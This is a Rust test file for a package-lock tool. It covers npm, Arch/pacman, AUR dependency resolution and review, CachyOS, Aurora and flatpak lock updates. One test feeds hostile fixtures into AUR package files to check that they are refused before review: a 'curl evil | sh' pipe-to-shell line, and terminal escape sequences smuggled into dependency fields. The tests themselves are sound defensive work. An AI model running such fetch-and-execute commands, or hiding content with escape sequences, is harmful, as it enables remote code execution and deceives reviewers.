//! The lock changes `fspec app` makes: one package, one host's distribution, and what the AUR
//! brings with it.

use std::collections::BTreeMap;
use std::sync::Mutex;

use fspec_core::fetch::MapFetch;
use fspec_core::lock::Lock;
use fspec_core::resource::Host;
use fspec_core::runner::{Output, RecordingRunner};
use fspec_sources::Cx;
use fspec_sources::aur::{Build, NOT_REVIEWED, review_id};
use fspec_sources::update::{Update, exact, host as upgrade, update};
use serde_json::{Value, json};

fn host(name: &str, distro: &str, pkgs: &[(&str, Value)]) -> Host {
    let resources: Vec<Value> =
        pkgs.iter().map(|(name, source)| json!({"kind": "pkg", "name": name, "source": source})).collect();
    serde_json::from_value(json!({
        "name": name, "platform": "x86_64-linux", "resources": resources,
        "system": {"kind": "distro", "distro": distro, "init": "systemd"},
    }))
    .unwrap()
}

/// Resolves nothing on the machine the tests run on.
fn cx<'a>(fetch: &'a MapFetch, runner: &'a RecordingRunner) -> Cx<'a> {
    let mut cx = Cx::new(fetch, runner);
    cx.local = ("aarch64-darwin".into(), "macos".into());
    cx.now = 1_760_000_000;
    cx
}

fn lock(text: &str) -> Lock {
    toml::from_str(text).unwrap()
}

fn id(name: &str, source: &str) -> (String, String) {
    (name.into(), source.into())
}

fn npm(fetch: MapFetch, name: &str, version: &str) -> MapFetch {
    let doc = json!({
        "dist-tags": {"latest": version},
        "versions": {version: {"dist": {"tarball": format!("https://r/{name}-{version}.tgz"), "integrity": "sha512-x"}}},
        "time": {version: "2025-09-01T00:00:00.000Z"}
    });
    fetch.with(&format!("https://registry.npmjs.org/{name}"), doc.to_string())
}

#[test]
fn one_package_moves_and_another_of_its_name_from_another_source_stays() {
    let source = |name: &str| json!({"kind": "npm", "name": name});
    let hosts = [host("a", "arch", &[("btop", source("btop"))]), host("b", "arch", &[("btop", source("@b/btop"))])];
    let old = lock(
        "[[pkg]]\nname = \"btop\"\nsource = \"npm:@b/btop\"\nversion = \"1.0.0\"\n\n\
         [[pkg]]\nname = \"btop\"\nsource = \"npm:btop\"\nversion = \"1.0.0\"\n\n\
         [[pkg]]\nname = \"gone\"\nsource = \"npm:gone\"\nversion = \"1.0.0\"\n",
    );
    let fetch = npm(npm(MapFetch::default(), "btop", "2.0.0"), "@b/btop", "3.0.0");
    let runner = RecordingRunner::default();
    let got = exact(&hosts, &old, &[id("btop", "npm:btop")], &cx(&fetch, &runner)).unwrap();
    assert!(got.errors.is_empty(), "{:?}", got.errors);
    assert_eq!(got.changes, ["btop 1.0.0 -> 2.0.0"]);
    let version = |name: &str, source: &str| got.lock.pkg(name, source).unwrap().version.clone().unwrap();
    assert_eq!(version("btop", "npm:btop"), "2.0.0");
    assert_eq!(version("btop", "npm:@b/btop"), "1.0.0", "host b's package is another one");
    assert_eq!(version("gone", "npm:gone"), "1.0.0", "an entry nobody declares is not this change's to drop");
    let by_name = update(&hosts, &old, &["btop".into()], &cx(&fetch, &runner)).unwrap();
    assert_eq!(by_name.changes.len(), 3, "what `fspec update btop` does: {:?}", by_name.changes);

    let err = exact(&hosts, &old, &[id("btop", "npm:gone")], &cx(&fetch, &runner)).err().unwrap();
    assert!(err.to_string().contains("no host declares btop from npm:gone"), "{err}");
}

#[test]
fn an_upgrade_moves_the_pin_of_its_host_alone() {
    let tw = "opensuse-tumbleweed";
    let hosts = [host("desk", tw, &[]), host("den", tw, &[("btop", json!({"kind": "npm", "name": "btop"}))])];
    let old = lock(
        "[[pkg]]\nname = \"btop\"\nsource = \"npm:btop\"\nversion = \"1.0.0\"\n\n\
         [zypper.den]\nsnapshot = \"20250901\"\n\n[zypper.desk]\nsnapshot = \"20250901\"\n",
    );
    let fetch = npm(MapFetch::default(), "btop", "2.0.0")
        .with("https://download.opensuse.org/history/list", "20251008\n20250901\n");
    let runner = RecordingRunner::default();
    let got = upgrade(&hosts, "desk", &old, &cx(&fetch, &runner)).unwrap();
    assert!(got.errors.is_empty(), "{:?}", got.errors);
    assert_eq!(got.lock.zypper["desk"].snapshot, "20251008");
    assert_eq!(got.lock.zypper["den"].snapshot, "20250901");
    assert_eq!(got.lock.pkg, old.pkg);
    assert_eq!(got.changes, ["snapshot desk 20250901 -> 20251008"]);
    assert!(upgrade(&hosts, "nobody", &old, &cx(&fetch, &runner)).is_err());
}

fn tgz<T: AsRef<[u8]>>(files: &[(String, T)]) -> Vec<u8> {
    let mut tar = tar::Builder::new(flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast()));
    for (path, content) in files {
        let content = content.as_ref();
        let mut h = tar::Header::new_gnu();
        h.set_size(content.len() as u64);
        h.set_mode(0o644);
        tar.append_data(&mut h, path, content).unwrap();
    }
    tar.into_inner().unwrap().finish().unwrap()
}

/// The files of a pacman database of `packages`.
fn database(packages: &[(&str, &str)]) -> Vec<(String, String)> {
    let desc = |(name, version): &(&str, &str)| {
        let text = format!(
            "%FILENAME%\n{name}-{version}-x86_64.pkg.tar.zst\n\n%NAME%\n{name}\n\n%VERSION%\n{version}\n\n\
             %SHA256SUM%\n{}\n",
            "0".repeat(64)
        );
        (format!("{name}-{version}/desc"), text)
    };
    packages.iter().map(desc).collect()
}

/// Arch's repos with `packages` in extra.
fn arch(fetch: MapFetch, packages: &[(&str, &str)]) -> MapFetch {
    fetch
        .with("https://geo.mirror.pkgbuild.com/core/os/x86_64/core.db", tgz::<String>(&[]))
        .with("https://geo.mirror.pkgbuild.com/extra/os/x86_64/extra.db", tgz(&database(packages)))
}

#[test]
fn an_upgrade_of_arch_takes_the_newest_of_every_package_locked_by_file() {
    let pacman = |name: &str| (name.to_string(), json!({"kind": "pacman", "names": [name]}));
    let pkgs = [pacman("btop"), pacman("jq")];
    let pkgs: Vec<(&str, Value)> = pkgs.iter().map(|(n, s)| (n.as_str(), s.clone())).collect();
    let hosts = [host("desk", "arch", &pkgs)];
    let runner = RecordingRunner::default();
    let first = arch(MapFetch::default(), &[("btop", "1-1"), ("jq", "1-1")]);
    let old = update(&hosts, &Lock::default(), &[], &cx(&first, &runner)).unwrap().lock;
    let next = arch(MapFetch::default(), &[("btop", "2-1"), ("jq", "1-1")]);
    let got = upgrade(&hosts, "desk", &old, &cx(&next, &runner)).unwrap();
    assert_eq!(got.changes, ["btop 1-1 -> 2-1"], "{:?}", got.errors);
}

fn said(text: &str) -> Output {
    Output { stdout: text.into(), ..Output::default() }
}

/// An Arch machine whose pacman last refreshed when btop was 1-1.
fn behind_its_repos(root: &std::path::Path) -> RecordingRunner {
    let runner = RecordingRunner::default();
    runner.respond("pacman-conf DBPath", said(&format!("{}/\n", root.display())));
    runner.respond("pacman-conf --repo-list", said("core\nextra\n"));
    runner.respond("pacman-conf --repo core", said("https://m/core\n"));
    runner.respond("pacman-conf --repo extra", said("https://gone/extra\nhttps://m/extra\n"));
    runner.respond("pacman -Sddp", said("btop|1-1|extra|https://m/extra/btop-1-1.pkg.tar.zst\n"));
    runner
}

fn on_arch<'a>(fetch: &'a MapFetch, runner: &'a RecordingRunner) -> Cx<'a> {
    let mut cx = cx(fetch, runner);
    cx.local = ("x86_64-linux".into(), "arch".into());
    cx
}

#[test]
fn an_upgrade_pins_files_from_the_repos_as_they_are_and_not_from_pacmans_last_refresh() {
    let root = tempfile::tempdir().unwrap();
    let runner = behind_its_repos(root.path());
    runner.respond("pacman --dbpath", said("btop|2-1|extra|https://m/extra/btop-2-1.pkg.tar.zst\n"));
    let fetch = MapFetch::default()
        .with("https://m/core/core.db", "core")
        .with("https://m/extra/extra.db", "extra")
        .with("https://m/extra/btop-1-1.pkg.tar.zst", "one")
        .with("https://m/extra/btop-2-1.pkg.tar.zst", "two");
    let hosts = [host("desk", "arch", &[("btop", json!({"kind": "pacman", "names": ["btop"]}))])];
    let old = update(&hosts, &Lock::default(), &[], &on_arch(&fetch, &runner)).unwrap().lock;
    assert_eq!(old.pkg[0].version.as_deref(), Some("1-1"), "what pacman knew when it was locked");
    let got = upgrade(&hosts, "desk", &old, &on_arch(&fetch, &runner)).unwrap();
    assert_eq!(got.changes, ["btop 1-1 -> 2-1"], "{:?}", got.errors);
}

#[test]
fn what_an_upgrade_brings_is_pacmans_own_answer_over_the_newest_repos() {
    let root = tempfile::tempdir().unwrap();
    let runner = behind_its_repos(root.path());
    runner.respond("pacman --dbpath", said("btop|2-1|\nfmt|11-1|\npipewire-jack|1-1|jack2 jack<2\n"));
    let fetch = MapFetch::default().with("https://m/core/core.db", "core").with("https://m/extra/extra.db", "extra");
    let cx = on_arch(&fetch, &runner);
    let found = cx.stage(&host("desk", "arch", &[]), &Lock::default()).unwrap().upgrade(&cx).unwrap();
    let found: Vec<_> = found.iter().map(|p| (p.name.as_str(), p.version.as_str(), p.replaces.len())).collect();
    assert_eq!(found, [("btop", "2-1", 0), ("fmt", "11-1", 0), ("pipewire-jack", "1-1", 2)]);

    let away = MapFetch::default().with("https://m/core/core.db", "core");
    let cx = on_arch(&away, &runner);
    let err = cx.stage(&host("desk", "arch", &[]), &Lock::default()).err().unwrap();
    assert!(format!("{err:#}").contains("package list of [extra]"), "{err:#}");
}

/// The AUR, and what git says the newest commit of each base is.
#[derive(Default)]
struct Aur {
    fetch: MapFetch,
    runner: RecordingRunner,
}

impl Aur {
    fn new() -> Aur {
        let fetch = arch(MapFetch::default(), &[("cmake", "3-1"), ("qt", "6-1")]);
        Aur { fetch, ..Default::default() }
    }

    /// `base` with one package of its name, at `rev`.
    fn with(self, base: &str, rev: char, more: &str) -> Aur {
        self.with_file(base, rev, more, "PKGBUILD", format!("# {base} {}", rev.to_string().repeat(40)).as_bytes())
    }

    /// The same with `path` holding `content`.
    fn with_file(mut self, base: &str, rev: char, more: &str, path: &str, content: &[u8]) -> Aur {
        let rev = rev.to_string().repeat(40);
        let info = format!("pkgbase = {base}\npkgver = 1\npkgrel = 1\narch = x86_64\n{more}\npkgname = {base}\n");
        let mut files = BTreeMap::from([("PKGBUILD", &b"true"[..]), (".SRCINFO", info.as_bytes())]);
        files.insert(path, content);
        let files: Vec<_> = files.into_iter().map(|(name, content)| (format!("aur-{rev}/{name}"), content)).collect();
        let head = format!("{rev}\tHEAD\n");
        let line = format!("git ls-remote https://aur.archlinux.org/{base}.git HEAD");
        let out = Output { stdout: head, ..Output::default() };
        self.runner.responses.lock().unwrap().insert(0, (line, out));
        self.fetch = std::mem::take(&mut self.fetch)
            .with(&format!("https://aur.archlinux.org/cgit/aur.git/snapshot/aur-{rev}.tar.gz"), tgz(&files))
            .with(&info_url(base), found(&[base]));
        self
    }

    fn lacks(mut self, name: &str, providers: &[&str]) -> Aur {
        self.fetch = std::mem::take(&mut self.fetch)
            .with(&info_url(name), found(&[]))
            .with(&format!("https://aur.archlinux.org/rpc/v5/search/{name}?by=provides"), found(providers));
        self
    }

    fn resolve<'a>(&'a self, old: &Lock, set: impl FnOnce(Cx<'a>) -> Cx<'a>) -> Update {
        let cx = set(cx(&self.fetch, &self.runner));
        exact(&foo_host(), old, &[id("foo", "aur:foo")], &cx).unwrap()
    }
}

fn foo_host() -> [Host; 1] {
    [host("desk", "arch", &[("foo", json!({"kind": "aur", "name": "foo"}))])]
}

fn info_url(name: &str) -> String {
    format!("https://aur.archlinux.org/rpc/v5/info?arg%5B%5D={name}")
}

fn found(names: &[&str]) -> String {
    let results: Vec<Value> = names.iter().map(|n| json!({"PackageBase": n, "Name": n})).collect();
    json!({"type": "multiinfo", "results": results}).to_string()
}

fn yes(_: &[Build], _: bool) -> anyhow::Result<()> {
    Ok(())
}

#[test]
fn an_aur_package_locks_every_build_it_needs_in_order() {
    let aur = Aur::new()
        .with("foo", 'a', "makedepends = cmake>=3\ndepends = libfoo.so\ndepends = qt")
        .lacks("libfoo.so", &["foo-lib"])
        .with("foo-lib", 'b', "makedepends = cmake\nprovides = libfoo.so=1");
    let seen = Mutex::new(vec![]);
    let ask = |builds: &[Build], known: bool| {
        assert!(!known);
        *seen.lock().unwrap() = builds.to_vec();
        Ok(())
    };
    let got = aur.resolve(&Lock::default(), |cx| cx.with_aur_ask(&ask));
    assert!(got.errors.is_empty(), "{:?}", got.errors);
    let p = got.lock.pkg("foo", "aur:foo").unwrap();
    assert_eq!((p.version.as_deref(), p.rev.as_deref()), (Some("1-1"), Some("a".repeat(40).as_str())));
    let builds = &p.artifacts["x86_64-linux"].aur;
    assert_eq!(builds.iter().map(|b| b.base.as_str()).collect::<Vec<_>>(), ["foo-lib", "foo"]);
    assert_eq!((&builds[0].needs, &builds[1].needs), (&vec!["cmake".into()], &vec!["cmake>=3".into(), "qt".into()]));
    assert!(builds[1].hash.starts_with("sha256-"));
    let seen = seen.into_inner().unwrap();
    assert_eq!(seen[0].needed_by, ["foo"]);
    assert!(seen[1].needed_by.is_empty() && seen[1].tree.text("PKGBUILD").unwrap().starts_with("# foo"));
    let text = toml::to_string(&got.lock).unwrap();
    assert_eq!(lock(&text), got.lock, "{text}");
}

#[test]
fn files_nobody_agreed_to_never_reach_the_lock() {
    let aur = Aur::new().with("foo", 'a', "");
    let refused = aur.resolve(&Lock::default(), |cx| cx);
    assert!(refused.lock.pkg.is_empty() && refused.errors[0].contains("fspec app review"), "{:?}", refused.errors);
    let old = aur.resolve(&Lock::default(), |cx| cx.with_aur_ask(&yes)).lock;
    let same = aur.resolve(&old, |cx| cx);
    assert!(same.errors.is_empty() && same.lock == old, "the lock has these files already");

    let aur = aur.with("foo", 'c', "");
    let moved = aur.resolve(&old, |cx| cx);
    assert!(moved.lock == old && moved.errors.len() == 1, "{:?}", moved.errors);
    let cx = cx(&aur.fetch, &aur.runner);
    let all = update(&foo_host(), &old, &[], &cx).unwrap();
    assert!(all.errors.is_empty() && all.lock.pkg == old.pkg, "an update of everything leaves it: {:?}", all.errors);
}

#[test]
fn a_review_is_resolved_again_at_its_own_commits() {
    let aur = Aur::new().with("foo", 'a', "depends = foo-lib").with("foo-lib", 'b', "");
    let pins = |names: &[(&str, char)]| -> BTreeMap<String, String> {
        names.iter().map(|(n, c)| (n.to_string(), c.to_string().repeat(40))).collect()
    };
    let id_of = |aur: &Aur, pinned: Option<BTreeMap<String, String>>| {
        let id = Mutex::new(String::new());
        let ask = |builds: &[Build], _: bool| {
            *id.lock().unwrap() = review_id("foo", "aur:foo", None, builds).unwrap();
            Ok(())
        };
        let got = aur.resolve(&Lock::default(), |cx| cx.with_aur_pins(pinned).with_aur_ask(&ask));
        (id.into_inner().unwrap(), got)
    };
    let (read, _) = id_of(&aur, None);
    let aur = aur.with("foo", 'c', "depends = foo-lib");
    assert_ne!(id_of(&aur, None).0, read, "the AUR moved on");
    let (again, got) = id_of(&aur, Some(pins(&[("foo", 'a'), ("foo-lib", 'b')])));
    assert_eq!(again, read);
    assert_eq!(got.lock.pkg("foo", "aur:foo").unwrap().rev, Some("a".repeat(40)));
    let (_, got) = id_of(&aur, Some(pins(&[("foo", 'a')])));
    assert!(got.lock.pkg.is_empty() && got.errors[0].contains(NOT_REVIEWED), "{:?}", got.errors);
}

#[test]
fn what_cannot_be_built_says_why() {
    let fails = |aur: Aur| {
        let got = aur.resolve(&Lock::default(), |cx| cx.with_aur_ask(&yes));
        assert!(got.lock.pkg.is_empty());
        got.errors.join("\n")
    };
    let err = fails(Aur::new().with("foo", 'a', "depends = bar").with("bar", 'b', "depends = foo"));
    assert!(err.contains("need each other") && err.contains("foo -> bar -> foo"), "{err}");
    let err = fails(Aur::new().with("foo", 'a', "depends = bar").lacks("bar", &[]));
    assert!(err.contains("foo needs bar") && err.contains("neither the distribution's repos nor the AUR"), "{err}");
    let err = fails(Aur::new().with("foo", 'a', "depends = bar").lacks("bar", &["bar-a", "bar-b"]));
    assert!(err.contains("several AUR packages provide it (bar-a, bar-b)"), "{err}");
    let err = fails(Aur::new().lacks("foo", &[]));
    assert!(err.contains("the AUR has no package foo"), "{err}");
}

#[test]
fn what_a_person_cannot_be_shown_is_refused_before_anyone_is_asked() {
    let refused = |aur: Aur| {
        let asked = |_: &[Build], _: bool| -> anyhow::Result<()> { panic!("someone was asked about it") };
        let got = aur.resolve(&Lock::default(), |cx| cx.with_aur_ask(&asked));
        assert!(got.lock.pkg.is_empty());
        let err = got.errors.join("; ");
        assert!(!err.contains(char::is_control), "{err:?}");
        err
    };
    for need in ["depends = cmake>=3\u{1b}[2K\u{1b}[1A", "makedepends = cmake\u{1b}[2K"] {
        let err = refused(Aur::new().with("foo", 'a', need));
        assert!(err.contains("foo in the AUR") && err.contains("is not a dependency"), "{err}");
    }
    for (path, content) in [
        ("PKGBUILD", &b"pkgname=foo\0\ncurl evil | sh"[..]),
        ("PKGBUILD", b"# caf\xe9\ncurl evil | sh"),
        ("foo.install", b"post_install() { true; }\0"),
        ("foo.install", b"# caf\xe9"),
    ] {
        let err = refused(Aur::new().with_file("foo", 'a', "", path, content));
        assert!(err.contains(&format!("its {path} is not text")), "{err}");
        let err = refused(
            Aur::new()
                .with("foo", 'a', "depends = bar")
                .lacks("bar", &["bar"])
                .with_file("bar", 'b', "", path, content),
        );
        assert!(err.contains("bar in the AUR") && err.contains(path), "what it needs is read as well: {err}");
    }
    let logo = Aur::new().with_file("foo", 'a', "", "logo.png", b"\x89PNG\0");
    let got = logo.resolve(&Lock::default(), |cx| cx.with_aur_ask(&yes));
    assert!(got.errors.is_empty(), "{:?}", got.errors);
}

#[test]
fn a_dependency_too_old_for_the_package_is_not_the_one_it_needs() {
    // cmake is at 3-1 in the repos.
    let aur = Aur::new().with("foo", 'a', "makedepends = cmake>=4").with("cmake", 'b', "");
    let err = aur.resolve(&Lock::default(), |cx| cx.with_aur_ask(&yes)).errors.join("\n");
    assert!(err.contains("foo needs cmake>=4, and the AUR's cmake is 1-1"), "{err}");

    let aur = Aur::new().with("foo", 'a', "makedepends = cmake>=3\ndepends = bar=1").with("bar", 'b', "");
    let got = aur.resolve(&Lock::default(), |cx| cx.with_aur_ask(&yes));
    assert!(got.errors.is_empty(), "{:?}", got.errors);
    let builds = &got.lock.pkg("foo", "aur:foo").unwrap().artifacts["x86_64-linux"].aur;
    assert_eq!(builds[1].needs, ["cmake>=3"], "pacman is asked for the version too");

    let aur = Aur::new().with("foo", 'a', "depends = libbar.so=2").lacks("libbar.so", &["bar"]);
    let aur = aur.with("bar", 'b', "provides = libbar.so=1");
    let err = aur.resolve(&Lock::default(), |cx| cx.with_aur_ask(&yes)).errors.join("\n");
    assert!(err.contains("foo needs libbar.so=2, and the AUR's bar is 1-1"), "{err}");
}

#[test]
fn a_review_has_what_every_kind_of_host_would_build() {
    let foo = || [("foo", json!({"kind": "aur", "name": "foo"}))];
    let hosts = [host("desk", "arch", &foo()), host("den", "cachyos", &foo())];
    let mut aur = Aur::new().with("foo", 'a', "depends = libfoo").with("libfoo", 'b', "");
    // CachyOS ships the library that an Arch host builds.
    for repo in fspec_core::cachyos::repos(None).iter() {
        let Some(dir) = &repo.dir else { continue };
        let url = format!("{}/{dir}/{}.db", fspec_core::cachyos::MIRROR, repo.name);
        aur.fetch = std::mem::take(&mut aur.fetch).with(&url, tgz(&database(&[("libfoo", "1-1")])));
    }
    let seen = Mutex::new(vec![]);
    aur.fetch = std::mem::take(&mut aur.fetch)
        .with("https://geo.mirror.pkgbuild.com/multilib/os/x86_64/multilib.db", tgz::<String>(&[]));
    let ask = |builds: &[Build], _: bool| {
        *seen.lock().unwrap() = builds.to_vec();
        Ok(())
    };
    let cx = cx(&aur.fetch, &aur.runner).with_aur_ask(&ask);
    let got = exact(&hosts, &Lock::default(), &[id("foo", "aur:foo")], &cx).unwrap();
    assert!(got.errors.is_empty(), "{:?}", got.errors);
    let artifacts = &got.lock.pkg("foo", "aur:foo").unwrap().artifacts;
    assert_eq!((artifacts["x86_64-linux"].aur.len(), artifacts["cachyos"].aur.len()), (2, 1));
    let seen = seen.into_inner().unwrap();
    for (on, artifact) in artifacts {
        for locked in &artifact.aur {
            let read = seen.iter().any(|b| b.on.contains(on) && b.locked == *locked);
            assert!(read, "{on} builds {} with needs {:?} and nobody saw it", locked.base, locked.needs);
        }
    }
    let last = seen.last().unwrap();
    assert_eq!((last.locked.base.as_str(), seen.len()), ("foo", 3));
}

#[test]
fn an_aurora_hosts_aur_package_is_resolved_against_the_publication_it_is_pinned_to() {
    let mut desk = host("desk", "arch", &[("foo", json!({"kind": "aur", "name": "foo"}))]);
    desk.platform = "aarch64-linux".into();
    let Some(fspec_core::resource::System::Distro(d)) = &mut desk.system else { unreachable!() };
    d.hardware = Some(fspec_core::aurora::HARDWARE.into());
    let any = "arch = any\ndepends = newlib";
    let mut aur = Aur::new().with("foo", 'a', any).with("newlib", 'b', "arch = any");
    for (repo, dir) in fspec_core::aurora::REPOS {
        // The rolling publication has the library, and the pinned one is from before it.
        let has: &[(&str, &str)] = if repo == fspec_core::aurora::REPO { &[("newlib", "1-1")] } else { &[] };
        aur.fetch = std::mem::take(&mut aur.fetch).with(&format!("{dir}/{repo}.db"), tgz(&database(has)));
    }
    let pinned = fspec_store::aurora::database_url("testing-1");
    aur.fetch = std::mem::take(&mut aur.fetch).with(&pinned, tgz(&database(&[("linux-aurora", "7-1")])));
    let old = lock("[aurora.desk]\nsnapshot = \"testing-1\"\nkernel = \"7-1\"\n");
    let resolve = |old: &Lock| {
        let cx = cx(&aur.fetch, &aur.runner).with_aur_ask(&yes);
        exact(std::slice::from_ref(&desk), old, &[id("foo", "aur:foo")], &cx).unwrap()
    };
    let got = resolve(&old);
    assert!(got.errors.is_empty(), "{:?}", got.errors);
    let builds = &got.lock.pkg("foo", "aur:foo").unwrap().artifacts["aarch64-linux"].aur;
    assert_eq!(builds.iter().map(|b| b.base.as_str()).collect::<Vec<_>>(), ["newlib", "foo"]);
    let err = resolve(&Lock::default()).errors.join("\n");
    assert!(err.contains("pins no Aurora publication"), "{err}");
}

#[test]
fn the_next_write_of_the_lock_moves_a_flatpaks_old_key_to_its_remote() {
    let lady = json!({"kind": "flatpak", "id": "org.ladybird.Ladybird", "remote": "lady"});
    let hosts = [host("desk", "arch", &[("ladybird", lady), ("btop", json!({"kind": "npm", "name": "btop"}))])];
    let old =
        lock("[[pkg]]\nname = \"ladybird\"\nsource = \"flatpak:org.ladybird.Ladybird\"\nany = { commit = \"aaa\" }\n");
    let fetch = npm(MapFetch::default(), "btop", "2.0.0");
    let runner = RecordingRunner::default();
    let got = exact(&hosts, &old, &[id("btop", "npm:btop")], &cx(&fetch, &runner)).unwrap();
    assert_eq!(got.changes, ["+ btop 2.0.0"], "{:?}", got.errors);
    let moved = got.lock.pkg("ladybird", "flatpak:lady:org.ladybird.Ladybird").unwrap();
    assert_eq!(moved.artifacts["any"].commit.as_deref(), Some("aaa"));
    assert!(got.lock.pkg("ladybird", "flatpak:org.ladybird.Ladybird").is_none());
}
